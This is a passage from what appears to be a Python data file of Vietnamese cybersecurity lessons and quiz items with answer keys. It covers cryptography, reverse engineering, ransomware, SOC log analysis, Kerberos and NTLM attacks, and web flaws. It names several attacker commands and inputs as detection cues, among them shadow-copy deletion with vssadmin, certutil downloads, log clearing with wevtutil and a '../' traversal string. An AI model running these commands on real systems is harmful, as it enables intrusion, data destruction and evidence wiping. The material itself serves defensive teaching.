       "ECDHE: Elliptic Curve Diffie-Hellman Ephemeral. Chữ E cuối (ephemeral) là thứ mang lại forward secrecy."),
      ("Tính chất giữ an toàn cho phiên cũ dù khoá server bị lộ sau này gọi là gì?", ["forward secrecy", "perfect forward secrecy", "pfs"],
       "TLS 1.3 bắt buộc forward secrecy bằng cách bỏ hẳn kiểu trao đổi khoá RSA tĩnh.")]),

    ("crypto", "Chế độ mã hoá khối: ECB, CBC, GCM",
     "AES chỉ mã hoá từng khối 16 byte; chế độ hoạt động quyết định cách ghép các khối. ECB mã hoá mỗi khối độc lập, nên hai khối rõ "
     "giống nhau cho ra hai khối mã giống nhau. Ảnh chú chim cánh cụt Tux mã hoá bằng ECB vẫn nhìn ra hình là ví dụ nổi tiếng.\n\n"
     "CBC trộn mỗi khối rõ với khối mã trước đó và cần vector khởi tạo (IV) ngẫu nhiên. CBC không có xác thực, nên nếu server để lộ "
     "việc padding sai hay đúng, kẻ tấn công giải được dữ liệu từng byte: tấn công padding oracle.\n\n"
     "Nên dùng chế độ có xác thực (AEAD) như GCM: vừa giữ bí mật vừa phát hiện dữ liệu bị sửa. Với GCM, tuyệt đối không dùng lại nonce "
     "với cùng một khoá.",
     [("AES mã hoá theo khối bao nhiêu byte?", ["16", "mười sáu"],
       "Khối AES luôn 128 bit, tức 16 byte; độ dài khoá (128, 192, 256 bit) là chuyện khác."),
      ("Tấn công lợi dụng việc server để lộ lỗi padding trong CBC tên là gì?", ["padding oracle", "padding oracle attack"],
       "Chỉ cần biết padding đúng hay sai, kẻ tấn công giải được bản mã mà không cần khoá. Mã hoá có xác thực chặn được kiểu này.")]),

    ("crypto", "Lưu mật khẩu cho đúng",
     "Không bao giờ lưu mật khẩu dạng rõ, và cũng đừng chỉ băm bằng MD5 hay SHA-256: các hàm này quá nhanh, GPU thử được hàng tỉ lần "
     "mỗi giây. Mật khẩu cần hàm băm chậm có chủ đích, có salt riêng cho mỗi người dùng và có tham số chi phí tăng dần theo phần cứng.\n\n"
     "Các lựa chọn được khuyến nghị: Argon2id (bản của Argon2, thuật toán thắng cuộc thi Password Hashing Competition năm 2015, tốn cả "
     "RAM lẫn CPU nên khó tăng tốc bằng GPU), scrypt, bcrypt, hoặc PBKDF2 với số vòng lặp lớn khi cần chuẩn FIPS.\n\n"
     "Thêm một lớp: pepper là bí mật dùng chung cất ngoài cơ sở dữ liệu (trong HSM hay cấu hình máy chủ), để lộ riêng database thì kẻ "
     "tấn công vẫn thiếu một mảnh.",
     [("Thuật toán nào thắng Password Hashing Competition năm 2015?", ["Argon2", "argon2id"],
       "Argon2 có ba biến thể; Argon2id là bản được OWASP khuyến nghị cho việc lưu mật khẩu."),
      ("Bí mật dùng chung cất ngoài database, trộn thêm vào mật khẩu gọi là gì?", ["pepper"],
       "Salt nằm cạnh hash trong database, còn pepper cố tình cất nơi khác để lộ database chưa đủ bẻ.")]),

    # ---------------- REVERSE ----------------
    ("reverse", "Thanh ghi, lời gọi hàm và lệnh nhảy",
     "Trên Linux x86-64, quy ước gọi hàm System V truyền 6 tham số nguyên đầu tiên qua RDI, RSI, RDX, RCX, R8, R9; giá trị trả về nằm "
     "ở RAX. Windows x64 thì chỉ 4 tham số qua RCX, RDX, R8, R9.\n\n"
     "Khi dịch ngược hàm kiểm tra mật khẩu, tìm lời gọi strcmp hoặc memcmp: tham số thứ nhất (RDI) và thứ hai (RSI) thường là chuỗi bạn "
     "nhập và chuỗi đúng. Lệnh `cmp` hoặc `test` theo sau là `je` (nhảy nếu bằng) hay `jne` (nhảy nếu khác), chính là chỗ chương trình "
     "rẽ nhánh đúng sai; đổi một lệnh nhảy là cách patch crackme kinh điển.\n\n"
     "Ghidra (do NSA phát hành, miễn phí) dịch mã máy ra mã giả C dễ đọc.",
     [("Trên Linux x86-64, giá trị trả về của hàm nằm ở thanh ghi nào?", ["RAX", "eax"],
       "RAX (hay EAX với giá trị 32 bit) giữ giá trị trả về, nên kết quả strcmp nằm ở đây ngay sau lời gọi."),
      ("Lệnh nhảy nào nhảy khi hai giá trị bằng nhau?", ["je", "jz"],
       "je (jump if equal) và jz (jump if zero) là cùng một opcode: nhảy khi cờ ZF bằng 1.")]),

    ("reverse", "Tràn bộ đệm và các lớp bảo vệ",
     "Tràn bộ đệm trên stack xảy ra khi chương trình chép dữ liệu dài hơn bộ đệm, ví dụ dùng `gets` hay `strcpy` không giới hạn. Dữ liệu "
     "tràn đè lên địa chỉ trả về đã lưu, nên khi hàm kết thúc, CPU nhảy tới nơi kẻ tấn công chọn.\n\n"
     "Có ba lớp bảo vệ chính. Stack canary: một giá trị ngẫu nhiên đặt trước địa chỉ trả về, bị đè thì chương trình tự dừng. NX (DEP "
     "trên Windows): vùng stack không được thực thi, nên không chạy thẳng shellcode trên stack. ASLR: xáo địa chỉ thư viện và stack "
     "mỗi lần chạy.\n\n"
     "Để vượt NX, kẻ tấn công ghép các mẩu lệnh có sẵn kết thúc bằng `ret`, gọi là ROP (Return-Oriented Programming). Lệnh `checksec` "
     "cho biết binary bật những bảo vệ nào.",
     [("Giá trị ngẫu nhiên đặt trước địa chỉ trả về để phát hiện tràn stack gọi là gì?", ["canary", "stack canary"],
       "Tên lấy từ chim hoàng yến trong mỏ than: chết trước để báo nguy. Canary bị đổi nghĩa là stack đã bị ghi đè."),
      ("Kỹ thuật ghép các mẩu lệnh kết thúc bằng ret để vượt NX gọi là gì?", ["ROP", "return oriented programming"],
       "ROP không cần chạy mã trên stack: nó dùng chính các đoạn mã hợp lệ đã có trong chương trình và thư viện.")]),

    ("reverse", "Phân tích tĩnh, động và mấy công cụ rẻ nhất",
     "Phân tích tĩnh là đọc chương trình mà không chạy: xem chuỗi, bảng import, dịch ngược. Phân tích động là chạy chương trình trong "
     "môi trường cô lập rồi quan sát.\n\n"
     "Với crackme đơn giản trên Linux, thử theo thứ tự rẻ nhất: `strings` để tìm chuỗi đọc được, rồi ltrace để theo dõi lời gọi thư "
     "viện. Nếu chương trình so mật khẩu bằng strcmp, ltrace in ra cả hai chuỗi đang được so, lộ luôn mật khẩu. Còn strace theo dõi "
     "system call như open, read, connect.\n\n"
     "Khi cần đi từng lệnh, dùng gdb (kèm pwndbg hoặc GEF cho dễ nhìn): đặt breakpoint bằng `break`, chạy bằng `run`, xem thanh ghi bằng "
     "`info registers`.",
     [("Công cụ nào theo dõi lời gọi thư viện và lộ chuỗi đang so bằng strcmp?", ["ltrace"],
       "ltrace móc vào các hàm thư viện động như strcmp, malloc, printf và in tham số của chúng."),
      ("Công cụ nào theo dõi system call?", ["strace"],
       "strace cho thấy chương trình mở file nào, kết nối đi đâu, rất hữu ích khi phân tích mã độc trên Linux.")]),

    # ---------------- MALWARE ----------------
    ("malware", "Ransomware hiện đại: tống tiền kép và RaaS",
     "Ransomware hiện đại gần như luôn tống tiền kép (double extortion): trước khi mã hoá, nhóm tấn công lấy cắp dữ liệu, rồi doạ công "
     "bố trên trang rò rỉ nếu nạn nhân không trả tiền. Vì vậy chỉ có bản sao lưu thôi là chưa đủ.\n\n"
     "Nhiều nhóm hoạt động theo mô hình RaaS (Ransomware-as-a-Service): nhóm lõi viết mã độc và vận hành hạ tầng, các affiliate đi xâm "
     "nhập và chia phần tiền chuộc. Đường vào phổ biến: lỗ hổng trên thiết bị biên như VPN, firewall; RDP mở ra Internet với mật khẩu "
     "yếu; và email lừa đảo.\n\n"
     "Trước khi mã hoá, chúng thường xoá shadow copy bằng `vssadmin delete shadows /all /quiet` để chặn khôi phục. Lệnh này xuất hiện "
     "trong log là tín hiệu khẩn cấp.",
     [("Mô hình nhóm lõi cho affiliate thuê mã độc tống tiền viết tắt là gì?", ["RaaS", "ransomware as a service"],
       "RaaS biến ransomware thành dịch vụ: affiliate không cần biết viết mã độc, chỉ cần biết xâm nhập."),
      ("Công cụ Windows nào bị dùng để xoá shadow copy?", ["vssadmin"],
       "vssadmin quản lý Volume Shadow Copy. Ngoài nó, kẻ tấn công còn dùng wmic shadowcopy delete hoặc wbadmin.")]),

    ("malware", "YARA: luật săn mã độc",
     "YARA nhận diện mã độc bằng luật mô tả mẫu. Mỗi luật có phần `strings` khai báo chuỗi văn bản, chuỗi hex hoặc biểu thức chính quy, "
     "và phần condition quy định khi nào luật khớp, ví dụ `2 of ($s*)` hoặc `uint16(0) == 0x5A4D`, tức file bắt đầu bằng MZ.\n\n"
     "Luật tốt dựa vào thứ khó thay đổi: chuỗi đặc trưng trong mã, cấu trúc, hằng số mã hoá; thay vì hash của cả file, vì chỉ cần đổi một "
     "byte là hash khác hẳn.\n\n"
     "Nhiều dịch vụ như VirusTotal cho chạy luật YARA để săn mẫu mới. Trong ứng cứu sự cố, quét bộ nhớ và ổ đĩa bằng luật YARA giúp tìm "
     "các máy khác cùng nhiễm một họ mã độc.",
     [("Phần nào của luật YARA quy định khi nào luật khớp?", ["condition"],
       "condition là biểu thức logic dùng các chuỗi đã khai báo, kích thước file, giá trị ở vị trí nhất định…"),
      ("Giá trị 0x5A4D ứng với hai ký tự nào ở đầu file?", ["MZ"],
       "x86 lưu little-endian nên 0x5A4D đọc ra byte 4D 5A, tức MZ: chữ ký của file thực thi Windows.")]),

    ("malware", "C2, beaconing và LOLBins",
     "Sau khi lây nhiễm, mã độc liên lạc với máy chủ điều khiển (C2, command and control) để nhận lệnh. Kiểu phổ biến là beaconing: cứ "
     "sau một khoảng thời gian lại gọi về, kèm độ lệch ngẫu nhiên gọi là jitter để bớt lộ. Trong lưu lượng mạng, các kết nối đều đặn tới "
     "cùng một đích là dấu hiệu đáng ngờ.\n\n"
     "Để né phát hiện, kẻ tấn công dùng LOLBins (Living Off the Land Binaries): chương trình hợp pháp có sẵn của Windows như certutil, "
     "mshta, rundll32, powershell để tải và chạy mã. Ví dụ `certutil -urlcache -f http://... a.exe` vốn là công cụ chứng chỉ nhưng tải "
     "được file.\n\n"
     "Dự án LOLBAS liệt kê các binary như vậy cùng cách phát hiện.",
     [("Độ lệch ngẫu nhiên thêm vào chu kỳ beacon gọi là gì?", ["jitter"],
       "Jitter làm khoảng cách giữa các lần gọi về không đều, nhưng thống kê trên nhiều giờ vẫn lộ ra nhịp đều đặn."),
      ("Công cụ chứng chỉ có sẵn của Windows nào hay bị lạm dụng để tải file?", ["certutil"],
       "certutil -urlcache tải file từ Internet; nó cũng hay bị dùng để giải mã Base64 bằng -decode.")]),

    # ---------------- LINUX ----------------
    ("linux", "Quyền file Linux và /etc/shadow",
     "Mỗi file Linux có quyền cho ba nhóm: chủ sở hữu, nhóm và người khác. Mỗi nhóm có ba bit: đọc r = 4, ghi w = 2, thực thi x = 1. "
     "Cộng lại ra một chữ số bát phân: 7 là rwx, 6 là rw-, 5 là r-x, 4 là r--. Vậy `chmod 640 file` nghĩa là chủ đọc ghi, nhóm chỉ đọc, "
     "người khác không có quyền gì.\n\n"
     "File /etc/shadow chứa hash mật khẩu nên chỉ root (và nhóm shadow) đọc được, còn /etc/passwd ai cũng đọc được vì chỉ chứa thông tin "
     "tài khoản. Nếu người thường ghi được /etc/passwd, kẻ tấn công có thể thêm một dòng tài khoản UID 0 và thành root.\n\n"
     "Thư mục /tmp có sticky bit (chữ t ở cuối, như drwxrwxrwt): ai cũng ghi được nhưng chỉ xoá được file của mình.",
     [("Quyền rw- viết dạng số là mấy?", ["6", "sáu"],
       "r = 4 cộng w = 2 bằng 6. Quyền 600 cho file khoá SSH riêng là ví dụ hay gặp."),
      ("File nào chứa hash mật khẩu người dùng?", ["/etc/shadow", "etc/shadow", "shadow"],
       "/etc/shadow chỉ root đọc được. Đọc được nó là có thể mang hash đi bẻ offline.")]),

    ("linux", "Điều tra đăng nhập SSH",
     "Khi điều tra một máy chủ Linux, đăng nhập SSH là chỗ nhìn đầu tiên. Trên Debian và Ubuntu, log xác thực nằm ở /var/log/auth.log; "
     "trên RHEL và các bản tương tự là /var/log/secure. Dòng \"Failed password\" lặp lại từ một IP là dò mật khẩu; \"Accepted publickey\" "
     "cho biết ai đăng nhập bằng khoá.\n\n"
     "Trên hệ dùng systemd, `journalctl -u ssh` (hoặc `-u sshd`) xem log của dịch vụ SSH. Lệnh `last` đọc /var/log/wtmp để liệt kê các lần "
     "đăng nhập, `lastb` đọc các lần thất bại.\n\n"
     "Kiểm tra thêm `~/.ssh/authorized_keys` của từng tài khoản: kẻ tấn công rất hay thêm khoá công khai của mình vào đây để quay lại mà "
     "không cần mật khẩu.",
     [("Trên Ubuntu, log xác thực SSH nằm ở file nào?", ["/var/log/auth.log", "var/log/auth.log", "auth.log"],
       "auth.log ghi mọi lần xác thực: SSH, sudo, su. Trên RHEL tìm ở /var/log/secure."),
      ("Kẻ tấn công hay thêm khoá công khai vào file nào để quay lại?", ["authorized_keys", "~/.ssh/authorized_keys", ".ssh/authorized_keys"],
       "Mỗi dòng trong authorized_keys là một khoá được phép đăng nhập. Dòng lạ, nhất là của root, cần xoá và điều tra.")]),

    ("linux", "Cron: lịch chạy và lỗ hổng leo quyền",
     "Cron chạy lệnh theo lịch, và cũng là chỗ kẻ tấn công ưa dùng để duy trì truy cập. Mỗi dòng crontab có 5 trường thời gian: phút, giờ, "
     "ngày trong tháng, tháng, ngày trong tuần, rồi tới lệnh. `*/5 * * * *` nghĩa là cứ 5 phút một lần.\n\n"
     "Cần kiểm tra crontab của từng người dùng (`crontab -l`), file /etc/crontab và các thư mục /etc/cron.d, /etc/cron.daily… Trên hệ "
     "systemd, xem thêm timer bằng `systemctl list-timers`.\n\n"
     "Kịch bản leo quyền quen thuộc: root chạy định kỳ một script mà người thường ghi được. Chèn một dòng vào đó là lần chạy kế tiếp sẽ "
     "chạy với quyền root. Công cụ pspy theo dõi tiến trình mới mà không cần root, giúp bắt được các tác vụ chạy ngầm như vậy.",
     [("Một dòng crontab có mấy trường thời gian?", ["5", "năm"],
       "Phút, giờ, ngày, tháng, thứ. Mẹo nhớ thứ tự: từ đơn vị nhỏ tới lớn, thứ trong tuần đứng cuối."),
      ("Công cụ nào theo dõi tiến trình mới mà không cần quyền root?", ["pspy"],
       "pspy đọc /proc liên tục và theo dõi sự kiện hệ thống file, nên thấy được lệnh cron của root chạy lúc nào.")]),

    # ---------------- Bổ sung 22/12/2026: việc hằng ngày của người trực SOC và mấy kỹ thuật hay gặp ----------------
    ("soc", "Ai đang đọc bộ nhớ của lsass.exe?",
     "`lsass.exe` là tiến trình Windows lo việc đăng nhập, nên trong bộ nhớ của nó có hash mật khẩu và vé Kerberos của những người đang đăng nhập. "
     "Đọc được bộ nhớ ấy là lấy được tài khoản của người khác, vì vậy đây là chỗ kẻ tấn công nhắm tới ngay sau khi có quyền admin.\n\n"
     "Sysmon ghi việc một tiến trình mở tiến trình khác ở Event ID 10. Thấy đích là lsass.exe thì nhìn sang tiến trình nguồn: phần mềm diệt virus "
     "mở lsass là chuyện thường, còn một file lạ nằm trong thư mục Temp thì không.\n\n"
     "Kẻ tấn công cũng hay mượn đồ có sẵn: gọi `rundll32.exe` nạp thư viện `comsvcs.dll` để ghi bộ nhớ lsass ra file. Cách phòng mạnh nhất là "
     "Credential Guard, nó cất các bí mật này vào một vùng được ảo hoá tách riêng, admin cũng không đọc được.",
     [("Thư viện có sẵn nào của Windows hay bị mượn để ghi bộ nhớ lsass ra file?", ["comsvcs.dll", "comsvcs"],
       "comsvcs.dll có sẵn hàm MiniDump. Dòng lệnh rundll32 đi kèm comsvcs.dll gần như luôn đáng mở điều tra."),
      ("Tính năng nào cất bí mật của lsass vào vùng ảo hoá tách riêng?", ["Credential Guard"],
       "Credential Guard dùng ảo hoá để tách phần giữ hash và vé Kerberos, nên đọc bộ nhớ lsass không còn lấy được chúng.")]),

    ("soc", "4688 và 4104: máy đã chạy lệnh gì",
     "Muốn biết trên một máy Windows đã chạy những gì, có hai sự kiện nên mở đầu tiên. Event ID 4688 trong log Security ghi mỗi khi một tiến trình được "
     "tạo. Nhưng mặc định nó không kèm dòng lệnh: phải bật thêm chính sách ghi command line, nếu không bạn chỉ thấy tên file.\n\n"
     "Với PowerShell thì xem Event ID 4104, còn gọi là script block logging. Nó ghi nội dung đoạn mã đúng lúc được thực thi, nên các lớp che giấu như "
     "Base64 thường đã được gỡ. Vì vậy một lệnh nhìn rối mắt ở 4688 lại hay hiện nguyên hình ở 4104.\n\n"
     "Cách làm quen thuộc: thấy `powershell.exe` ở 4688, ghi lại thời điểm và tên máy, rồi sang 4104 cùng lúc đó để đọc nội dung thật.",
     [("Event ID nào trong log Security ghi việc tạo tiến trình?", ["4688"],
       "4688 là 'A new process has been created'. Nhớ bật chính sách ghi dòng lệnh, không thì thiếu mất phần quan trọng nhất."),
      ("Event ID nào ghi nội dung đoạn mã PowerShell lúc thực thi?", ["4104"],
       "4104 nằm trong log Microsoft-Windows-PowerShell/Operational. Đoạn mã lồng nhiều lớp thì mỗi lớp được ghi thành một sự kiện.")]),

    ("soc", "Dò một mật khẩu trên nghìn tài khoản",
     "Brute force kiểu cũ thử nghìn mật khẩu vào một tài khoản, và bị khoá sau vài lần. Password spraying làm ngược lại: lấy một mật khẩu dễ đoán, "
     "ví dụ tên công ty kèm năm, rồi thử lên từng tài khoản một. Mỗi tài khoản chỉ sai một lần nên không ai bị khoá.\n\n"
     "Trong log, dấu hiệu là nhiều sự kiện 4625 (đăng nhập hỏng) từ cùng một địa chỉ nhưng tên người dùng khác nhau liên tục. Nếu chỉ đếm số lần sai "
     "theo từng tài khoản thì bạn sẽ bỏ lỡ nó.\n\n"
     "Khi có tài khoản bị khoá thật, máy chủ tên miền ghi Event ID 4740, kèm tên máy gửi yêu cầu. Cách phòng hiệu quả nhất là bật xác thực đa yếu tố, "
     "và chặn sẵn các mật khẩu quá phổ biến.",
     [("Thử một mật khẩu lên rất nhiều tài khoản gọi là gì?", ["password spraying", "spraying", "password spray"],
       "Spraying né được chính sách khoá tài khoản vì mỗi người chỉ sai một lần. Hãy đếm theo địa chỉ nguồn, đừng chỉ đếm theo tài khoản."),
      ("Event ID nào báo một tài khoản bị khoá?", ["4740"],
       "Với tài khoản tên miền, 4740 ghi trên domain controller, có trường Caller Computer Name cho biết yêu cầu sai đến từ máy nào.")]),

    ("soc", "Báo nhầm, bỏ sót, và cái nào đáng sợ hơn",
     "Mỗi cảnh báo có thể rơi vào bốn ô. Cảnh báo kêu và có tấn công thật là true positive. Cảnh báo kêu mà không có gì là false positive, "
     "tức báo nhầm. Không kêu và cũng không có gì là true negative. Ô nguy hiểm nhất là false negative: có tấn công thật mà không cảnh báo nào kêu.\n\n"
     "Báo nhầm làm người trực mệt và sinh thói quen bấm bỏ qua. Vì vậy khi đóng một cảnh báo nhầm, nên ghi rõ vì sao nó nhầm, để người viết luật còn "
     "chỉnh lại. Nhưng chỉnh quá tay thì lại sinh ra bỏ sót.\n\n"
     "Để biết đội trực làm tốt không, người ta hay đo MTTD, thời gian trung bình để phát hiện, và MTTR, thời gian trung bình để phản ứng hoặc xử lý xong.",
     [("Có tấn công thật mà không cảnh báo nào kêu thì gọi là gì?", ["false negative", "FN"],
       "False negative không hiện trên màn hình nên khó biết mình đang bỏ sót. Săn tìm mối đe doạ (threat hunting) sinh ra để lấp chỗ này."),
      ("Thời gian trung bình để phát hiện sự cố viết tắt là gì?", ["MTTD"],
       "MTTD là Mean Time To Detect. MTTR là phần sau đó, tính từ lúc đã phát hiện.")]),

    ("network", "HTTPS che gì, và để lộ gì",
     "HTTPS mã hoá nội dung, nhưng người đứng giữa vẫn biết bạn vào trang nào. Lý do nằm ở gói đầu tiên của bắt tay TLS, gọi là ClientHello: trình duyệt "
     "gửi tên miền muốn vào trong một trường tên là SNI, và trường này thường không được mã hoá. Máy chủ cần nó để biết phải đưa chứng chỉ của trang nào, "
     "vì một địa chỉ IP có thể chứa hàng trăm trang.\n\n"
     "Với người trực SOC, đây là tin tốt: không giải mã được nội dung thì vẫn thấy máy nào nối tới tên miền nào, vào lúc nào, gửi đi bao nhiêu dữ liệu.\n\n"
     "Từ TLS 1.3, chứng chỉ của máy chủ đã được mã hoá. Một chuẩn mới hơn tên là ECH mã hoá luôn cả SNI, nên về sau cách nhìn này sẽ kém dần.",
     [("Trường nào trong TLS để lộ tên miền bạn đang vào?", ["SNI", "Server Name Indication"],
       "SNI là Server Name Indication. Tường lửa lọc web không giải mã HTTPS thường dựa vào chính trường này."),
      ("Gói đầu tiên của bắt tay TLS tên là gì?", ["ClientHello", "Client Hello"],
       "ClientHello mang theo SNI, phiên bản TLS và danh sách bộ mã. Danh sách này còn dùng để nhận ra phần mềm nào đang nói chuyện.")]),

    ("network", "Tuồn dữ liệu ra ngoài bằng DNS",
     "Nhiều mạng chặn gần hết đường ra, nhưng DNS thì hầu như luôn mở, vì thiếu nó không ai lướt web được. Kẻ tấn công lợi dụng điều đó: nhét dữ liệu vào "
     "phần tên miền con rồi hỏi tên miền do chính chúng quản lý. Mỗi câu hỏi mang theo một mẩu dữ liệu, còn lệnh gửi về hay nằm trong bản ghi TXT.\n\n"
     "Mỗi đoạn giữa hai dấu chấm trong tên miền chỉ dài tối đa 63 ký tự, nên muốn chuyển nhiều dữ liệu phải hỏi rất nhiều lần với các đoạn dài và "
     "trông vô nghĩa.\n\n"
     "Dấu hiệu để săn: một máy hỏi hàng nghìn tên miền con khác nhau của cùng một tên miền, tên con dài và ngẫu nhiên, hoặc nhiều bản ghi TXT bất thường. "
     "Cách phòng là bắt mọi máy hỏi qua máy chủ DNS nội bộ có ghi log.",
     [("Bản ghi DNS nào hay bị dùng để gửi lệnh về cho mã độc?", ["TXT"],
       "TXT chứa được văn bản tuỳ ý. Nó cũng có việc chính đáng như SPF và DKIM, nên phải nhìn kèm tần suất và tên miền."),
      ("Mỗi đoạn giữa hai dấu chấm trong tên miền dài tối đa bao nhiêu ký tự?", ["63"],
       "Giới hạn 63 khiến kẻ tấn công phải cắt dữ liệu thành nhiều mẩu, tạo ra lượng truy vấn lớn bất thường.")]),

    ("pentest", "Pass-the-Hash: không cần biết mật khẩu",
     "Với giao thức NTLM, Windows chứng minh danh tính bằng hash của mật khẩu chứ không bằng chính mật khẩu. Nghĩa là ai cầm được hash thì đăng nhập được luôn, "
     "khỏi cần bẻ. Kỹ thuật đó gọi là Pass-the-Hash.\n\n"
     "Nó nguy hiểm nhất khi cả công ty dùng chung một mật khẩu cho tài khoản quản trị cục bộ: chiếm một máy, lấy hash, rồi đi sang các máy còn lại. "
     "Microsoft làm công cụ LAPS để chặn đúng chuyện này: mỗi máy có một mật khẩu quản trị ngẫu nhiên riêng, tự đổi theo định kỳ.\n\n"
     "Trong log, hãy để ý sự kiện 4624 kiểu đăng nhập 3 (qua mạng) dùng NTLM, từ một máy trạm sang một máy trạm khác. Máy người dùng hiếm khi có lý do "
     "đăng nhập thẳng vào nhau.",
     [("Giao thức xác thực nào khiến Pass-the-Hash làm được?", ["NTLM"],
       "NTLM dùng hash làm khoá trả lời thử thách, nên hash có giá trị ngang mật khẩu. Kerberos dùng vé, và có kiểu tấn công riêng của nó."),
      ("Công cụ nào của Microsoft đặt mật khẩu quản trị cục bộ riêng cho từng máy?", ["LAPS", "Windows LAPS"],
       "LAPS lưu mật khẩu ngẫu nhiên của từng máy trong Active Directory hoặc Entra ID, nên hash lấy từ một máy không dùng được ở máy khác.")]),

    ("pentest", "AS-REP Roasting: tài khoản quên bật một ô",
     "Bình thường, muốn xin vé Kerberos bạn phải chứng minh mình biết mật khẩu trước. Bước đó gọi là pre-authentication. Nhưng mỗi tài khoản trong Active Directory "
     "có một ô cho phép tắt bước này, và có nơi tắt nó cho phần mềm cũ rồi quên luôn.\n\n"
     "Với tài khoản như vậy, ai cũng xin được một gói trả lời tên là AS-REP, trong đó có phần được mã hoá bằng khoá sinh từ mật khẩu. Mang về máy mình "
     "rồi bẻ bằng hashcat chế độ 18200, không sinh thêm lần đăng nhập sai nào.\n\n"
     "Người phòng thủ nhìn Event ID 4768, sự kiện xin vé đầu tiên, và tìm trường Pre-Authentication Type bằng 0. Cách sửa rất rẻ: rà các tài khoản đang tắt bước "
     "này rồi bật lại.",
     [("Event ID nào ghi việc xin vé Kerberos đầu tiên?", ["4768"],
       "4768 là yêu cầu TGT. Khi Pre-Authentication Type bằng 0, tài khoản đó không đòi chứng minh mật khẩu trước. Đừng nhầm với 4769 của Kerberoasting."),
      ("Hashcat dùng chế độ số mấy để bẻ AS-REP?", ["18200"],
       "18200 dành cho AS-REP mã hoá kiểu RC4 (etype 23). Kerberoasting cùng kiểu mã hoá thì dùng 13100.")]),

    ("web", "CSRF: bấm một link, mất một tài khoản",
     "Trình duyệt có thói quen tự gửi kèm cookie khi có yêu cầu tới một trang, dù yêu cầu ấy xuất phát từ trang khác. CSRF lợi dụng đúng thói quen đó: bạn đang đăng nhập "
     "một trang, mở trang độc ở tab bên cạnh, trang độc âm thầm gửi lệnh đổi email sang trang kia, và máy chủ thấy cookie hợp lệ nên làm theo.\n\n"
     "Cách phòng kinh điển là CSRF token: một chuỗi ngẫu nhiên nằm trong biểu mẫu, trang khác không đọc được nên không giả được.\n\n"
     "Trình duyệt cũng góp một tay bằng thuộc tính cookie tên là SameSite. Giá trị Strict không gửi cookie khi yêu cầu đến từ trang khác. Giá trị Lax, là mặc định "
     "của Chrome, vẫn gửi khi người dùng bấm link để mở trang, nhưng không gửi với biểu mẫu POST từ trang khác.",
     [("Thuộc tính cookie nào hạn chế việc gửi cookie từ trang khác?", ["SameSite"],
       "SameSite có ba giá trị: Strict, Lax và None. Đặt None thì bắt buộc phải kèm Secure."),
      ("Chrome mặc định coi cookie là giá trị nào nếu trang không ghi rõ?", ["Lax"],
       "Lax chặn được phần lớn CSRF qua POST, nhưng thao tác quan trọng làm bằng GET thì vẫn hở. Vì vậy vẫn cần CSRF token.")]),

    ("web", "Path traversal: đi lùi ra khỏi thư mục",
     "Một trang tải tài liệu có địa chỉ kiểu `download?file=baocao.pdf`. Nếu máy chủ ghép thẳng tên đó vào đường dẫn, kẻ tấn công gửi `../../../../etc/passwd`: "
     "mỗi cụm `../` là lùi một thư mục, và cuối cùng ra tới gốc hệ thống.\n\n"
     "File /etc/passwd hay được dùng để thử vì máy Linux nào cũng có, và tài khoản nào cũng đọc được. Bản thân nó không chứa mật khẩu, nhưng đọc được nó thì thường cũng đọc được "
     "file cấu hình và mã nguồn của trang.\n\n"
     "Nặng hơn là khi ứng dụng không chỉ đọc mà còn chạy file đó như mã, gọi là LFI. Lúc ấy kẻ tấn công tìm cách ghi mã vào một file log rồi bắt trang nạp file log. "
     "Cách sửa: đổi đường dẫn về dạng tuyệt đối trước, rồi mới kiểm tra nó có còn nằm trong thư mục cho phép không.",
     [("File Linux nào hay được đọc để thử path traversal?", ["/etc/passwd", "etc/passwd"],
       "/etc/passwd có trên mọi máy Linux và ai cũng đọc được, nên là phép thử chắc ăn. Hash mật khẩu nằm ở /etc/shadow, người thường không đọc được."),
      ("Lỗi khiến ứng dụng nạp và chạy file cục bộ viết tắt là gì?", ["LFI", "Local File Inclusion"],
       "LFI là Local File Inclusion. Kết hợp với việc ghi được mã vào log, nó có thể thành chạy lệnh từ xa.")]),

    ("web", "Web shell: cửa sau nằm ngay trong trang web",
     "Trang web cho tải ảnh lên mà không kiểm tra kỹ thì có ngày nhận một file .php hoặc .aspx. Mở file đó bằng trình duyệt là máy chủ chạy nó, và kẻ tấn công có một ô "
     "gõ lệnh từ xa. File như vậy gọi là web shell.\n\n"
     "Tìm web shell bằng tên file rất khó, vì nó hay đội tên vô hại. Nhìn cây tiến trình thì dễ hơn: trên máy chủ IIS, tiến trình phục vụ web là `w3wp.exe`. "
     "Nó mà đẻ ra `cmd.exe` hay `powershell.exe` thì rất đáng ngờ, vì trang web bình thường hiếm khi cần mở cửa sổ lệnh.\n\n"
     "Trên Linux, dấu hiệu tương tự là tài khoản www-data chạy những lệnh như `whoami` hay `id`. Phòng bằng cách lưu file tải lên ở nơi không được phép thực thi, "
     "và tự đặt lại tên file.",
     [("Tiến trình phục vụ web của IIS tên là gì?", ["w3wp.exe", "w3wp"],
       "w3wp.exe là IIS worker process. Quan hệ w3wp.exe sinh ra cmd.exe là một trong những luật phát hiện đáng giá nhất cho máy chủ web Windows."),
      ("File độc cho phép gõ lệnh qua trang web gọi là gì?", ["web shell", "webshell"],
       "Web shell sống sót qua cả việc vá lỗ hổng, nên vá xong vẫn phải đi tìm và xoá.")]),

    ("dfir", "Khi log bị xoá, chính việc xoá để lại dấu",
     "Kẻ tấn công hay dọn dấu vết bằng cách xoá log, ví dụ dùng lệnh `wevtutil cl Security`. Nhưng Windows ghi lại chính hành động đó. Khi log Security bị xoá, "
     "trong log mới xuất hiện Event ID 1102, kèm tên tài khoản đã xoá. Khi một log khác bị xoá, log System có Event ID 104.\n\n"
     "Hai sự kiện này rất hiếm trong đời thường. Quản trị viên hiếm khi có lý do xoá log Security, nên thấy 1102 thì coi là nghiêm trọng cho tới khi có người "
     "đứng ra nhận.\n\n"
     "Bài học lớn hơn là đừng để log chỉ nằm trên máy sinh ra nó. Đẩy log về một máy chủ tập trung ngay lúc phát sinh, thì kẻ tấn công có xoá trên máy bạn vẫn còn bản sao.",
     [("Event ID nào báo log Security vừa bị xoá?", ["1102"],
       "1102 ghi cả tài khoản thực hiện. Vì nó nằm trong log mới sau khi xoá, xoá lần nữa thì lại sinh thêm một 1102."),
      ("Event ID nào trong log System báo một log khác bị xoá?", ["104"],
       "104 ghi tên log bị xoá, ví dụ System hay PowerShell Operational. Nên đặt cảnh báo cho cả 104 lẫn 1102.")]),

    ("dfir", "Giữ bằng chứng sao cho không ai cãi được",
